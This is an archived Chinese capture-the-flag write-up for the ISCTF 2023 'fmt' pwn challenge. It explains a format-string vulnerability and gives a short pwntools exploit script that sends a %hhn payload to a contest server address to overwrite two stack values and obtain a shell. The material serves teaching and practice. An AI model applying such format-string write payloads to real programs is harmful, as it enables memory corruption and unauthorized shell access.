---
title: isctf2023 - fmt
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/03/fmt
published_at: '2023-12-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:73b5806d9bdf311d68e901f66faca23b0c661322ba10fead74b266e16a3ae4df
---

> **原文标题**：isctf2023 - fmt
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/03/fmt>
> **发布日期**：2023-12-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

保护全开
ghidra分析为64位程序

## 解题思路

这题是要将栈上的2个int值修改成特定数字就给shell，作者已将地址放在栈上，
gdb动调格式化字符串的参数，发现这2个地址均可访问到，那么直接使用%n将数字写入即可

（我看作者还在buf上放了地址的后8位，估计我这个是非预期解吧）

## EXPLOIT

```iseeu
from pwn import *
def payload(lo):
    global sh
    if lo:
        sh = process('./fmt')
    else:
        sh = remote('43.249.195.138', 22188)
    if lo & 0b10:
        gdb.attach(sh)

    # 第8个参数和第9个参数刚好是那2个地址，分别写入0x12和0x34即可
    # 给新手一个提醒，在同一条printf语句中，%n统计的是累计打印出的字符数
    # %hhn是将地址视为byte *向其中写入数字
    sh.sendline(b'%18d%8$hhn%34d%9$hhn')
    sh.interactive()

payload(0)
```

Done.
